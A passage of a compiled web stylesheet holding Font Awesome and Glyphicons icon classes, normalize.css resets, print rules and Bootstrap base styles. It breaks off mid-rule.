    .fa-cc-mastercard:before {
      content: ""
    }

    .fa-cc-discover:before {
      content: ""
    }

    .fa-cc-amex:before {
      content: ""
    }

    .fa-cc-paypal:before {
      content: ""
    }

    .fa-cc-stripe:before {
      content: ""
    }

    .fa-bell-slash:before {
      content: ""
    }

    .fa-bell-slash-o:before {
      content: ""
    }

    .fa-trash:before {
      content: ""
    }

    .fa-copyright:before {
      content: ""
    }

    .fa-at:before {
      content: ""
    }

    .fa-eyedropper:before {
      content: ""
    }

    .fa-paint-brush:before {
      content: ""
    }

    .fa-birthday-cake:before {
      content: ""
    }

    .fa-area-chart:before {
      content: ""
    }

    .fa-pie-chart:before {
      content: ""
    }

    .fa-line-chart:before {
      content: ""
    }

    .fa-lastfm:before {
      content: ""
    }

    .fa-lastfm-square:before {
      content: ""
    }

    .fa-toggle-off:before {
      content: ""
    }

    .fa-toggle-on:before {
      content: ""
    }

    .fa-bicycle:before {
      content: ""
    }

    .fa-bus:before {
      content: ""
    }

    .fa-ioxhost:before {
      content: ""
    }

    .fa-angellist:before {
      content: ""
    }

    .fa-cc:before {
      content: ""
    }

    .fa-ils:before,
    .fa-shekel:before,
    .fa-sheqel:before {
      content: ""
    }

    .fa-meanpath:before {
      content: ""
    }

    .fa-buysellads:before {
      content: ""
    }

    .fa-connectdevelop:before {
      content: ""
    }

    .fa-dashcube:before {
      content: ""
    }

    .fa-forumbee:before {
      content: ""
    }

    .fa-leanpub:before {
      content: ""
    }

    .fa-sellsy:before {
      content: ""
    }

    .fa-shirtsinbulk:before {
      content: ""
    }

    .fa-simplybuilt:before {
      content: ""
    }

    .fa-skyatlas:before {
      content: ""
    }

    .fa-cart-plus:before {
      content: ""
    }

    .fa-cart-arrow-down:before {
      content: ""
    }

    .fa-diamond:before {
      content: ""
    }

    .fa-ship:before {
      content: ""
    }

    .fa-user-secret:before {
      content: ""
    }

    .fa-motorcycle:before {
      content: ""
    }

    .fa-street-view:before {
      content: ""
    }

    .fa-heartbeat:before {
      content: ""
    }

    .fa-venus:before {
      content: ""
    }

    .fa-mars:before {
      content: ""
    }

    .fa-mercury:before {
      content: ""
    }

    .fa-intersex:before,
    .fa-transgender:before {
      content: ""
    }

    .fa-transgender-alt:before {
      content: ""
    }

    .fa-venus-double:before {
      content: ""
    }

    .fa-mars-double:before {
      content: ""
    }

    .fa-venus-mars:before {
      content: ""
    }

    .fa-mars-stroke:before {
      content: ""
    }

    .fa-mars-stroke-v:before {
      content: ""
    }

    .fa-mars-stroke-h:before {
      content: ""
    }

    .fa-neuter:before {
      content: ""
    }

    .fa-genderless:before {
      content: ""
    }

    .fa-facebook-official:before {
      content: ""
    }

    .fa-pinterest-p:before {
      content: ""
    }

    .fa-whatsapp:before {
      content: ""
    }

    .fa-server:before {
      content: ""
    }

    .fa-user-plus:before {
      content: ""
    }

    .fa-user-times:before {
      content: ""
    }

    .fa-bed:before,
    .fa-hotel:before {
      content: ""
    }

    .fa-viacoin:before {
      content: ""
    }

    .fa-train:before {
      content: ""
    }

    .fa-subway:before {
      content: ""
    }

    .fa-medium:before {
      content: ""
    }

    .fa-y-combinator:before,
    .fa-yc:before {
      content: ""
    }

    .fa-optin-monster:before {
      content: ""
    }

    .fa-opencart:before {
      content: ""
    }

    .fa-expeditedssl:before {
      content: ""
    }

    .fa-battery-4:before,
    .fa-battery-full:before,
    .fa-battery:before {
      content: ""
    }

    .fa-battery-3:before,
    .fa-battery-three-quarters:before {
      content: ""
    }

    .fa-battery-2:before,
    .fa-battery-half:before {
      content: ""
    }

    .fa-battery-1:before,
    .fa-battery-quarter:before {
      content: ""
    }

    .fa-battery-0:before,
    .fa-battery-empty:before {
      content: ""
    }

    .fa-mouse-pointer:before {
      content: ""
    }

    .fa-i-cursor:before {
      content: ""
    }

    .fa-object-group:before {
      content: ""
    }

    .fa-object-ungroup:before {
      content: ""
    }

    .fa-sticky-note:before {
      content: ""
    }

    .fa-sticky-note-o:before {
      content: ""
    }

    .fa-cc-jcb:before {
      content: ""
    }

    .fa-cc-diners-club:before {
      content: ""
    }

    .fa-clone:before {
      content: ""
    }

    .fa-balance-scale:before {
      content: ""
    }

    .fa-hourglass-o:before {
      content: ""
    }

    .fa-hourglass-1:before,
    .fa-hourglass-start:before {
      content: ""
    }

    .fa-hourglass-2:before,
    .fa-hourglass-half:before {
      content: ""
    }

    .fa-hourglass-3:before,
    .fa-hourglass-end:before {
      content: ""
    }

    .fa-hourglass:before {
      content: ""
    }

    .fa-hand-grab-o:before,
    .fa-hand-rock-o:before {
      content: ""
    }

    .fa-hand-paper-o:before,
    .fa-hand-stop-o:before {
      content: ""
    }

    .fa-hand-scissors-o:before {
      content: ""
    }

    .fa-hand-lizard-o:before {
      content: ""
    }

    .fa-hand-spock-o:before {
      content: ""
    }

    .fa-hand-pointer-o:before {
      content: ""
    }

    .fa-hand-peace-o:before {
      content: ""
    }

    .fa-trademark:before {
      content: ""
    }

    .fa-registered:before {
      content: ""
    }

    .fa-creative-commons:before {
      content: ""
    }

    .fa-gg:before {
      content: ""
    }

    .fa-gg-circle:before {
      content: ""
    }

    .fa-tripadvisor:before {
      content: ""
    }

    .fa-odnoklassniki:before {
      content: ""
    }

    .fa-odnoklassniki-square:before {
      content: ""
    }

    .fa-get-pocket:before {
      content: ""
    }

    .fa-wikipedia-w:before {
      content: ""
    }

    .fa-safari:before {
      content: ""
    }

    .fa-chrome:before {
      content: ""
    }

    .fa-firefox:before {
      content: ""
    }

    .fa-opera:before {
      content: ""
    }

    .fa-internet-explorer:before {
      content: ""
    }

    .fa-television:before,
    .fa-tv:before {
      content: ""
    }

    .fa-contao:before {
      content: ""
    }

    .fa-500px:before {
      content: ""
    }

    .fa-amazon:before {
      content: ""
    }

    .fa-calendar-plus-o:before {
      content: ""
    }

    .fa-calendar-minus-o:before {
      content: ""
    }

    .fa-calendar-times-o:before {
      content: ""
    }

    .fa-calendar-check-o:before {
      content: ""
    }

    .fa-industry:before {
      content: ""
    }

    .fa-map-pin:before {
      content: ""
    }

    .fa-map-signs:before {
      content: ""
    }

    .fa-map-o:before {
      content: ""
    }

    .fa-map:before {
      content: ""
    }

    .fa-commenting:before {
      content: ""
    }

    .fa-commenting-o:before {
      content: ""
    }

    .fa-houzz:before {
      content: ""
    }

    .fa-vimeo:before {
      content: ""
    }

    .fa-black-tie:before {
      content: ""
    }

    .fa-fonticons:before {
      content: ""
    }

    .fa-reddit-alien:before {
      content: ""
    }

    .fa-edge:before {
      content: ""
    }

    .fa-credit-card-alt:before {
      content: ""
    }

    .fa-codiepie:before {
      content: ""
    }

    .fa-modx:before {
      content: ""
    }

    .fa-fort-awesome:before {
      content: ""
    }

    .fa-usb:before {
      content: ""
    }

    .fa-product-hunt:before {
      content: ""
    }

    .fa-mixcloud:before {
      content: ""
    }

    .fa-scribd:before {
      content: ""
    }

    .fa-pause-circle:before {
      content: ""
    }

    .fa-pause-circle-o:before {
      content: ""
    }

    .fa-stop-circle:before {
      content: ""
    }

    .fa-stop-circle-o:before {
      content: ""
    }

    .fa-shopping-bag:before {
      content: ""
    }

    .fa-shopping-basket:before {
      content: ""
    }

    .fa-hashtag:before {
      content: ""
    }

    .fa-bluetooth:before {
      content: ""
    }

    .fa-bluetooth-b:before {
      content: ""
    }

    .fa-percent:before {
      content: ""
    }

    .fa-gitlab:before {
      content: ""
    }

    .fa-wpbeginner:before {
      content: ""
    }

    .fa-wpforms:before {
      content: ""
    }

    .fa-envira:before {
      content: ""
    }

    .fa-universal-access:before {
      content: ""
    }

    .fa-wheelchair-alt:before {
      content: ""
    }

    .fa-question-circle-o:before {
      content: ""
    }

    .fa-blind:before {
      content: ""
    }

    .fa-audio-description:before {
      content: ""
    }

    .fa-volume-control-phone:before {
      content: ""
    }

    .fa-braille:before {
      content: ""
    }

    .fa-assistive-listening-systems:before {
      content: ""
    }

    .fa-american-sign-language-interpreting:before,
    .fa-asl-interpreting:before {
      content: ""
    }

    .fa-deaf:before,
    .fa-deafness:before,
    .fa-hard-of-hearing:before {
      content: ""
    }

    .fa-glide:before {
      content: ""
    }

    .fa-glide-g:before {
      content: ""
    }

    .fa-sign-language:before,
    .fa-signing:before {
      content: ""
    }

    .fa-low-vision:before {
      content: ""
    }

    .fa-viadeo:before {
      content: ""
    }

    .fa-viadeo-square:before {
      content: ""
    }

    .fa-snapchat:before {
      content: ""
    }

    .fa-snapchat-ghost:before {
      content: ""
    }

    .fa-snapchat-square:before {
      content: ""
    }

    .fa-pied-piper:before {
      content: ""
    }

    .fa-first-order:before {
      content: ""
    }

    .fa-yoast:before {
      content: ""
    }

    .fa-themeisle:before {
      content: ""
    }

    .fa-google-plus-circle:before,
    .fa-google-plus-official:before {
      content: ""
    }

    .fa-fa:before,
    .fa-font-awesome:before {
      content: ""
    }

    .fa-handshake-o:before {
      content: ""
    }

    .fa-envelope-open:before {
      content: ""
    }

    .fa-envelope-open-o:before {
      content: ""
    }

    .fa-linode:before {
      content: ""
    }

    .fa-address-book:before {
      content: ""
    }

    .fa-address-book-o:before {
      content: ""
    }

    .fa-address-card:before,
    .fa-vcard:before {
      content: ""
    }

    .fa-address-card-o:before,
    .fa-vcard-o:before {
      content: ""
    }

    .fa-user-circle:before {
      content: ""
    }

    .fa-user-circle-o:before {
      content: ""
    }

    .fa-user-o:before {
      content: ""
    }

    .fa-id-badge:before {
      content: ""
    }

    .fa-drivers-license:before,
    .fa-id-card:before {
      content: ""
    }

    .fa-drivers-license-o:before,
    .fa-id-card-o:before {
      content: ""
    }

    .fa-quora:before {
      content: ""
    }

    .fa-free-code-camp:before {
      content: ""
    }

    .fa-telegram:before {
      content: ""
    }

    .fa-thermometer-4:before,
    .fa-thermometer-full:before,
    .fa-thermometer:before {
      content: ""
    }

    .fa-thermometer-3:before,
    .fa-thermometer-three-quarters:before {
      content: ""
    }

    .fa-thermometer-2:before,
    .fa-thermometer-half:before {
      content: ""
    }

    .fa-thermometer-1:before,
    .fa-thermometer-quarter:before {
      content: ""
    }

    .fa-thermometer-0:before,
    .fa-thermometer-empty:before {
      content: ""
    }

    .fa-shower:before {
      content: ""
    }

    .fa-bath:before,
    .fa-bathtub:before,
    .fa-s15:before {
      content: ""
    }

    .fa-podcast:before {
      content: ""
    }

    .fa-window-maximize:before {
      content: ""
    }

    .fa-window-minimize:before {
      content: ""
    }

    .fa-window-restore:before {
      content: ""
    }

    .fa-times-rectangle:before,
    .fa-window-close:before {
      content: ""
    }

    .fa-times-rectangle-o:before,
    .fa-window-close-o:before {
      content: ""
    }

    .fa-bandcamp:before {
      content: ""
    }

    .fa-grav:before {
      content: ""
    }

    .fa-etsy:before {
      content: ""
    }

    .fa-imdb:before {
      content: ""
    }

    .fa-ravelry:before {
      content: ""
    }

    .fa-eercast:before {
      content: ""
    }

    .fa-microchip:before {
      content: ""
    }

    .fa-snowflake-o:before {
      content: ""
    }

    .fa-superpowers:before {
      content: ""
    }

    .fa-wpexplorer:before {
      content: ""
    }

    .fa-meetup:before {
      content: ""
    }

    input[type=number] {
      -moz-appearance: textfield
    }

    input[type=number]::-webkit-inner-spin-button,
    input[type=number]::-webkit-outer-spin-button {
      -webkit-appearance: none;
      margin: 0;
      height: auto
    }

    html {
      font-family: sans-serif;
      -ms-text-size-adjust: 100%;
      -webkit-text-size-adjust: 100%
    }

    article,
    aside,
    details,
    figcaption,
    figure,
    footer,
    header,
    hgroup,
    main,
    menu,
    nav,
    section,
    summary {
      display: block
    }

    audio,
    canvas,
    progress,
    video {
      display: inline-block;
      vertical-align: baseline
    }

    audio:not([controls]) {
      display: none;
      height: 0
    }

    [hidden],
    template {
      display: none
    }

    a:active,
    a:hover {
      outline: 0
    }

    abbr[title] {
      border-bottom: none;
      text-decoration: underline;
      -webkit-text-decoration: underline dotted;
      text-decoration: underline dotted
    }

    b,
    optgroup,
    strong {
      font-weight: 700
    }

    dfn {
      font-style: italic
    }

    h1 {
      margin: .67em 0
    }

    mark {
      background: #ff0;
      color: #000
    }

    sub,
    sup {
      font-size: 75%;
      line-height: 0;
      position: relative;
      vertical-align: baseline
    }

    sup {
      top: -.5em
    }

    sub {
      bottom: -.25em
    }

    img {
      border: 0;
      vertical-align: middle
    }

    svg:not(:root) {
      overflow: hidden
    }

    code,
    kbd,
    pre,
    samp {
      font-size: 1em
    }

    button,
    input,
    optgroup,
    select,
    textarea {
      color: inherit;
      font: inherit;
      margin: 0
    }

    button {
      overflow: visible
    }

    button,
    select {
      text-transform: none
    }

    button,
    html input[type=button],
    input[type=reset],
    input[type=submit] {
      -webkit-appearance: button;
      cursor: pointer
    }

    button[disabled],
    html input[disabled] {
      cursor: default
    }

    button::-moz-focus-inner,
    input::-moz-focus-inner {
      border: 0;
      padding: 0
    }

    input {
      line-height: normal
    }

    input[type=checkbox],
    input[type=radio] {
      box-sizing: border-box;
      padding: 0
    }

    input[type=search]::-webkit-search-cancel-button,
    input[type=search]::-webkit-search-decoration {
      -webkit-appearance: none
    }

    textarea {
      overflow: auto
    }

    td,
    th {
      padding: 0
    }

    @media print {

      *,
      :after,
      :before {
        color: #000 !important;
        text-shadow: none !important;
        background: 0 0 !important;
        box-shadow: none !important
      }

      a,
      a:visited {
        text-decoration: underline
      }

      a[href]:after {
        content: " (" attr(href) ")"
      }

      abbr[title]:after {
        content: " (" attr(title) ")"
      }

      a[href^="#"]:after,
      a[href^="javascript:"]:after {
        content: ""
      }

      blockquote,
      pre {
        border: 1px solid #999;
        page-break-inside: avoid
      }

      thead {
        display: table-header-group
      }

      img,
      tr {
        page-break-inside: avoid
      }

      img {
        max-width: 100% !important
      }

      h2,
      h3,
      p {
        orphans: 3;
        widows: 3
      }

      h2,
      h3 {
        page-break-after: avoid
      }

      .navbar {
        display: none
      }

      .btn>.caret,
      .dropup>.btn>.caret {
        border-top-color: #000 !important
      }

      .label {
        border: 1px solid #000
      }

      .table,
      ng2-smart-table table {
        border-collapse: collapse !important
      }

      .table td,
      .table th,
      ng2-smart-table table td,
      ng2-smart-table table th {
        background-color: #fff !important
      }

      .table-bordered td,
      .table-bordered th {
        border: 1px solid #ddd !important
      }
    }

    @font-face {
      font-family: "Glyphicons Halflings";
      src: url(glyphicons-halflings-regular.f4769f9bdb7466be6508.eot);
      src: url(glyphicons-halflings-regular.f4769f9bdb7466be6508.eot?#iefix) format("embedded-opentype"), url(glyphicons-halflings-regular.448c34a56d699c29117a.woff2) format("woff2"), url(glyphicons-halflings-regular.fa2772327f55d8198301.woff) format("woff"), url(glyphicons-halflings-regular.e18bbf611f2a2e43afc0.ttf) format("truetype"), url(glyphicons-halflings-regular.89889688147bd7575d63.svg#glyphicons_halflingsregular) format("svg")
    }

    .glyphicon {
      position: relative;
      top: 1px;
      display: inline-block;
      font-family: "Glyphicons Halflings";
      font-style: normal;
      font-weight: 400;
      line-height: 1;
      -webkit-font-smoothing: antialiased;
      -moz-osx-font-smoothing: grayscale
    }

    .glyphicon-asterisk:before {
      content: "\002a"
    }

    .glyphicon-plus:before {
      content: "\002b"
    }

    .glyphicon-eur:before,
    .glyphicon-euro:before {
      content: "\20ac"
    }

    .glyphicon-minus:before {
      content: "\2212"
    }

    .glyphicon-cloud:before {
      content: "\2601"
    }

    .glyphicon-envelope:before {
      content: "\2709"
    }

    .glyphicon-pencil:before {
      content: "\270f"
    }

    .glyphicon-glass:before {
      content: "\e001"
    }

    .glyphicon-music:before {
      content: "\e002"
    }

    .glyphicon-search:before {
      content: "\e003"
    }

    .glyphicon-heart:before {
      content: "\e005"
    }

    .glyphicon-star:before {
      content: "\e006"
    }

    .glyphicon-star-empty:before {
      content: "\e007"
    }

    .glyphicon-user:before {
      content: "\e008"
    }

    .glyphicon-film:before {
      content: "\e009"
    }

    .glyphicon-th-large:before {
      content: "\e010"
    }

    .glyphicon-th:before {
      content: "\e011"
    }

    .glyphicon-th-list:before {
      content: "\e012"
    }

    .glyphicon-ok:before {
      content: "\e013"
    }

    .glyphicon-remove:before {
      content: "\e014"
    }

    .glyphicon-zoom-in:before {
      content: "\e015"
    }

    .glyphicon-zoom-out:before {
      content: "\e016"
    }

    .glyphicon-off:before {
      content: "\e017"
    }

    .glyphicon-signal:before {
      content: "\e018"
    }

    .glyphicon-cog:before {
      content: "\e019"
    }

    .glyphicon-trash:before {
      content: "\e020"
    }

    .glyphicon-home:before {
      content: "\e021"
    }

    .glyphicon-file:before {
      content: "\e022"
    }

    .glyphicon-time:before {
      content: "\e023"
    }

    .glyphicon-road:before {
      content: "\e024"
    }

    .glyphicon-download-alt:before {
      content: "\e025"
    }

    .glyphicon-download:before {
      content: "\e026"
    }

    .glyphicon-upload:before {
      content: "\e027"
    }

    .glyphicon-inbox:before {
      content: "\e028"
    }

    .glyphicon-play-circle:before {
      content: "\e029"
    }

    .glyphicon-repeat:before {
      content: "\e030"
    }

    .glyphicon-refresh:before {
      content: "\e031"
    }

    .glyphicon-list-alt:before {
      content: "\e032"
    }

    .glyphicon-lock:before {
      content: "\e033"
    }

    .glyphicon-flag:before {
      content: "\e034"
    }

    .glyphicon-headphones:before {
      content: "\e035"
    }

    .glyphicon-volume-off:before {
      content: "\e036"
    }

    .glyphicon-volume-down:before {
      content: "\e037"
    }

    .glyphicon-volume-up:before {
      content: "\e038"
    }

    .glyphicon-qrcode:before {
      content: "\e039"
    }

    .glyphicon-barcode:before {
      content: "\e040"
    }

    .glyphicon-tag:before {
      content: "\e041"
    }

    .glyphicon-tags:before {
      content: "\e042"
    }

    .glyphicon-book:before {
      content: "\e043"
    }

    .glyphicon-bookmark:before {
      content: "\e044"
    }

    .glyphicon-print:before {
      content: "\e045"
    }

    .glyphicon-camera:before {
      content: "\e046"
    }

    .glyphicon-font:before {
      content: "\e047"
    }

    .glyphicon-bold:before {
      content: "\e048"
    }

    .glyphicon-italic:before {
      content: "\e049"
    }

    .glyphicon-text-height:before {
      content: "\e050"
    }

    .glyphicon-text-width:before {
      content: "\e051"
    }

    .glyphicon-align-left:before {
      content: "\e052"
    }

    .glyphicon-align-center:before {
      content: "\e053"
    }

    .glyphicon-align-right:before {
      content: "\e054"
    }

    .glyphicon-align-justify:before {
      content: "\e055"
    }

    .glyphicon-list:before {
      content: "\e056"
    }

    .glyphicon-indent-left:before {
      content: "\e057"
    }

    .glyphicon-indent-right:before {
      content: "\e058"
    }

    .glyphicon-facetime-video:before {
      content: "\e059"
    }

    .glyphicon-picture:before {
      content: "\e060"
    }

    .glyphicon-map-marker:before {
      content: "\e062"
    }

    .glyphicon-adjust:before {
      content: "\e063"
    }

    .glyphicon-tint:before {
      content: "\e064"
    }

    .glyphicon-edit:before {
      content: "\e065"
    }

    .glyphicon-share:before {
      content: "\e066"
    }

    .glyphicon-check:before {
      content: "\e067"
    }

    .glyphicon-move:before {
      content: "\e068"
    }

    .glyphicon-step-backward:before {
      content: "\e069"
    }

    .glyphicon-fast-backward:before {
      content: "\e070"
    }

    .glyphicon-backward:before {
      content: "\e071"
    }

    .glyphicon-play:before {
      content: "\e072"
    }

    .glyphicon-pause:before {
      content: "\e073"
    }

    .glyphicon-stop:before {
      content: "\e074"
    }

    .glyphicon-forward:before {
      content: "\e075"
    }

    .glyphicon-fast-forward:before {
      content: "\e076"
    }

    .glyphicon-step-forward:before {
      content: "\e077"
    }

    .glyphicon-eject:before {
      content: "\e078"
    }

    .glyphicon-chevron-left:before {
      content: "\e079"
    }

    .glyphicon-chevron-right:before {
      content: "\e080"
    }

    .glyphicon-plus-sign:before {
      content: "\e081"
    }

    .glyphicon-minus-sign:before {
      content: "\e082"
    }

    .glyphicon-remove-sign:before {
      content: "\e083"
    }

    .glyphicon-ok-sign:before {
      content: "\e084"
    }

    .glyphicon-question-sign:before {
      content: "\e085"
    }

    .glyphicon-info-sign:before {
      content: "\e086"
    }

    .glyphicon-screenshot:before {
      content: "\e087"
    }

    .glyphicon-remove-circle:before {
      content: "\e088"
    }

    .glyphicon-ok-circle:before {
      content: "\e089"
    }

    .glyphicon-ban-circle:before {
      content: "\e090"
    }

    .glyphicon-arrow-left:before {
      content: "\e091"
    }

    .glyphicon-arrow-right:before {
      content: "\e092"
    }

    .glyphicon-arrow-up:before {
      content: "\e093"
    }

    .glyphicon-arrow-down:before {
      content: "\e094"
    }

    .glyphicon-share-alt:before {
      content: "\e095"
    }

    .glyphicon-resize-full:before {
      content: "\e096"
    }

    .glyphicon-resize-small:before {
      content: "\e097"
    }

    .glyphicon-exclamation-sign:before {
      content: "\e101"
    }

    .glyphicon-gift:before {
      content: "\e102"
    }

    .glyphicon-leaf:before {
      content: "\e103"
    }

    .glyphicon-fire:before {
      content: "\e104"
    }

    .glyphicon-eye-open:before {
      content: "\e105"
    }

    .glyphicon-eye-close:before {
      content: "\e106"
    }

    .glyphicon-warning-sign:before {
      content: "\e107"
    }

    .glyphicon-plane:before {
      content: "\e108"
    }

    .glyphicon-calendar:before {
      content: "\e109"
    }

    .glyphicon-random:before {
      content: "\e110"
    }

    .glyphicon-comment:before {
      content: "\e111"
    }

    .glyphicon-magnet:before {
      content: "\e112"
    }

    .glyphicon-chevron-up:before {
      content: "\e113"
    }

    .glyphicon-chevron-down:before {
      content: "\e114"
    }

    .glyphicon-retweet:before {
      content: "\e115"
    }

    .glyphicon-shopping-cart:before {
      content: "\e116"
    }

    .glyphicon-folder-close:before {
      content: "\e117"
    }

    .glyphicon-folder-open:before {
      content: "\e118"
    }

    .glyphicon-resize-vertical:before {
      content: "\e119"
    }

    .glyphicon-resize-horizontal:before {
      content: "\e120"
    }

    .glyphicon-hdd:before {
      content: "\e121"
    }

    .glyphicon-bullhorn:before {
      content: "\e122"
    }

    .glyphicon-bell:before {
      content: "\e123"
    }

    .glyphicon-certificate:before {
      content: "\e124"
    }

    .glyphicon-thumbs-up:before {
      content: "\e125"
    }

    .glyphicon-thumbs-down:before {
      content: "\e126"
    }

    .glyphicon-hand-right:before {
      content: "\e127"
    }

    .glyphicon-hand-left:before {
      content: "\e128"
    }

    .glyphicon-hand-up:before {
      content: "\e129"
    }

    .glyphicon-hand-down:before {
      content: "\e130"
    }

    .glyphicon-circle-arrow-right:before {
      content: "\e131"
    }

    .glyphicon-circle-arrow-left:before {
      content: "\e132"
    }

    .glyphicon-circle-arrow-up:before {
      content: "\e133"
    }

    .glyphicon-circle-arrow-down:before {
      content: "\e134"
    }

    .glyphicon-globe:before {
      content: "\e135"
    }

    .glyphicon-wrench:before {
      content: "\e136"
    }

    .glyphicon-tasks:before {
      content: "\e137"
    }

    .glyphicon-filter:before {
      content: "\e138"
    }

    .glyphicon-briefcase:before {
      content: "\e139"
    }

    .glyphicon-fullscreen:before {
      content: "\e140"
    }

    .glyphicon-dashboard:before {
      content: "\e141"
    }

    .glyphicon-paperclip:before {
      content: "\e142"
    }

    .glyphicon-heart-empty:before {
      content: "\e143"
    }

    .glyphicon-link:before {
      content: "\e144"
    }

    .glyphicon-phone:before {
      content: "\e145"
    }

    .glyphicon-pushpin:before {
      content: "\e146"
    }

    .glyphicon-usd:before {
      content: "\e148"
    }

    .glyphicon-gbp:before {
      content: "\e149"
    }

    .glyphicon-sort:before {
      content: "\e150"
    }

    .glyphicon-sort-by-alphabet:before {
      content: "\e151"
    }

    .glyphicon-sort-by-alphabet-alt:before {
      content: "\e152"
    }

    .glyphicon-sort-by-order:before {
      content: "\e153"
    }

    .glyphicon-sort-by-order-alt:before {
      content: "\e154"
    }

    .glyphicon-sort-by-attributes:before {
      content: "\e155"
    }

    .glyphicon-sort-by-attributes-alt:before {
      content: "\e156"
    }

    .glyphicon-unchecked:before {
      content: "\e157"
    }

    .glyphicon-expand:before {
      content: "\e158"
    }

    .glyphicon-collapse-down:before {
      content: "\e159"
    }

    .glyphicon-collapse-up:before {
      content: "\e160"
    }

    .glyphicon-log-in:before {
      content: "\e161"
    }

    .glyphicon-flash:before {
      content: "\e162"
    }

    .glyphicon-log-out:before {
      content: "\e163"
    }

    .glyphicon-new-window:before {
      content: "\e164"
    }

    .glyphicon-record:before {
      content: "\e165"
    }

    .glyphicon-save:before {
      content: "\e166"
    }

    .glyphicon-open:before {
      content: "\e167"
    }

    .glyphicon-saved:before {
      content: "\e168"
    }

    .glyphicon-import:before {
      content: "\e169"
    }

    .glyphicon-export:before {
      content: "\e170"
    }

    .glyphicon-send:before {
      content: "\e171"
    }

    .glyphicon-floppy-disk:before {
      content: "\e172"
    }

    .glyphicon-floppy-saved:before {
      content: "\e173"
    }

    .glyphicon-floppy-remove:before {
      content: "\e174"
    }

    .glyphicon-floppy-save:before {
      content: "\e175"
    }

    .glyphicon-floppy-open:before {
      content: "\e176"
    }

    .glyphicon-credit-card:before {
      content: "\e177"
    }

    .glyphicon-transfer:before {
      content: "\e178"
    }

    .glyphicon-cutlery:before {
      content: "\e179"
    }

    .glyphicon-header:before {
      content: "\e180"
    }

    .glyphicon-compressed:before {
      content: "\e181"
    }

    .glyphicon-earphone:before {
      content: "\e182"
    }

    .glyphicon-phone-alt:before {
      content: "\e183"
    }

    .glyphicon-tower:before {
      content: "\e184"
    }

    .glyphicon-stats:before {
      content: "\e185"
    }

    .glyphicon-sd-video:before {
      content: "\e186"
    }

    .glyphicon-hd-video:before {
      content: "\e187"
    }

    .glyphicon-subtitles:before {
      content: "\e188"
    }

    .glyphicon-sound-stereo:before {
      content: "\e189"
    }

    .glyphicon-sound-dolby:before {
      content: "\e190"
    }

    .glyphicon-sound-5-1:before {
      content: "\e191"
    }

    .glyphicon-sound-6-1:before {
      content: "\e192"
    }

    .glyphicon-sound-7-1:before {
      content: "\e193"
    }

    .glyphicon-copyright-mark:before {
      content: "\e194"
    }

    .glyphicon-registration-mark:before {
      content: "\e195"
    }

    .glyphicon-cloud-download:before {
      content: "\e197"
    }

    .glyphicon-cloud-upload:before {
      content: "\e198"
    }

    .glyphicon-tree-conifer:before {
      content: "\e199"
    }

    .glyphicon-tree-deciduous:before {
      content: "\e200"
    }

    .glyphicon-cd:before {
      content: "\e201"
    }

    .glyphicon-save-file:before {
      content: "\e202"
    }

    .glyphicon-open-file:before {
      content: "\e203"
    }

    .glyphicon-level-up:before {
      content: "\e204"
    }

    .glyphicon-copy:before {
      content: "\e205"
    }

    .glyphicon-paste:before {
      content: "\e206"
    }

    .glyphicon-alert:before {
      content: "\e209"
    }

    .glyphicon-equalizer:before {
      content: "\e210"
    }

    .glyphicon-king:before {
      content: "\e211"
    }

    .glyphicon-queen:before {
      content: "\e212"
    }

    .glyphicon-pawn:before {
      content: "\e213"
    }

    .glyphicon-bishop:before {
      content: "\e214"
    }

    .glyphicon-knight:before {
      content: "\e215"
    }

    .glyphicon-baby-formula:before {
      content: "\e216"
    }

    .glyphicon-tent:before {
      content: "\26fa"
    }

    .glyphicon-blackboard:before {
      content: "\e218"
    }

    .glyphicon-bed:before {
      content: "\e219"
    }

    .glyphicon-apple:before {
      content: "\f8ff"
    }

    .glyphicon-erase:before {
      content: "\e221"
    }

    .glyphicon-hourglass:before {
      content: "\231b"
    }

    .glyphicon-lamp:before {
      content: "\e223"
    }

    .glyphicon-duplicate:before {
      content: "\e224"
    }

    .glyphicon-piggy-bank:before {
      content: "\e225"
    }

    .glyphicon-scissors:before {
      content: "\e226"
    }

    .glyphicon-bitcoin:before,
    .glyphicon-btc:before,
    .glyphicon-xbt:before {
      content: "\e227"
    }

    .glyphicon-jpy:before,
    .glyphicon-yen:before {
      content: "\00a5"
    }

    .glyphicon-rub:before,
    .glyphicon-ruble:before {
      content: "\20bd"
    }

    .glyphicon-scale:before {
      content: "\e230"
    }

    .glyphicon-ice-lolly:before {
      content: "\e231"
    }

    .glyphicon-ice-lolly-tasted:before {
      content: "\e232"
    }

    .glyphicon-education:before {
      content: "\e233"
    }

    .glyphicon-option-horizontal:before {
      content: "\e234"
    }

    .glyphicon-option-vertical:before {
      content: "\e235"
    }

    .glyphicon-menu-hamburger:before {
      content: "\e236"
    }

    .glyphicon-modal-window:before {
      content: "\e237"
    }

    .glyphicon-oil:before {
      content: "\e238"
    }

    .glyphicon-grain:before {
      content: "\e239"
    }

    .glyphicon-sunglasses:before {
      content: "\e240"
    }

    .glyphicon-text-size:before {
      content: "\e241"
    }

    .glyphicon-text-color:before {
      content: "\e242"
    }

    .glyphicon-text-background:before {
      content: "\e243"
    }

    .glyphicon-object-align-top:before {
      content: "\e244"
    }

    .glyphicon-object-align-bottom:before {
      content: "\e245"
    }

    .glyphicon-object-align-horizontal:before {
      content: "\e246"
    }

    .glyphicon-object-align-left:before {
      content: "\e247"
    }

    .glyphicon-object-align-vertical:before {
      content: "\e248"
    }

    .glyphicon-object-align-right:before {
      content: "\e249"
    }

    .glyphicon-triangle-right:before {
      content: "\e250"
    }

    .glyphicon-triangle-left:before {
      content: "\e251"
    }

    .glyphicon-triangle-bottom:before {
      content: "\e252"
    }

    .glyphicon-triangle-top:before {
      content: "\e253"
    }

    .glyphicon-console:before {
      content: "\e254"
    }

    .glyphicon-superscript:before {
      content: "\e255"
    }

    .glyphicon-subscript:before {
      content: "\e256"
    }

    .glyphicon-menu-left:before {
      content: "\e257"
    }

    .glyphicon-menu-right:before {
      content: "\e258"
    }

    .glyphicon-menu-down:before {
      content: "\e259"
    }

    .glyphicon-menu-up:before {
      content: "\e260"
    }

    *,
    :after,
    :before {
      box-sizing: border-box
    }

    html {
      font-size: 10px;
      -webkit-tap-highlight-color: transparent
    }

    body {
      margin: 0;
      font-size: 16px;
      line-height: 1.42857143;
      color: #333
    }

    button,
    input,
    select,
    textarea {
      font-family: inherit;
      font-size: inherit;
      line-height: inherit
    }

    a {
      background-color: transparent;
      color: #337ab7;
      text-decoration: none
    }

    a:focus,
    a:hover {
      color: #23527c;
      text-decoration: underline
    }

    a:focus {
      outline: -webkit-focus-ring-color auto 5px;
      outline-offset: -2px
    }

    figure {
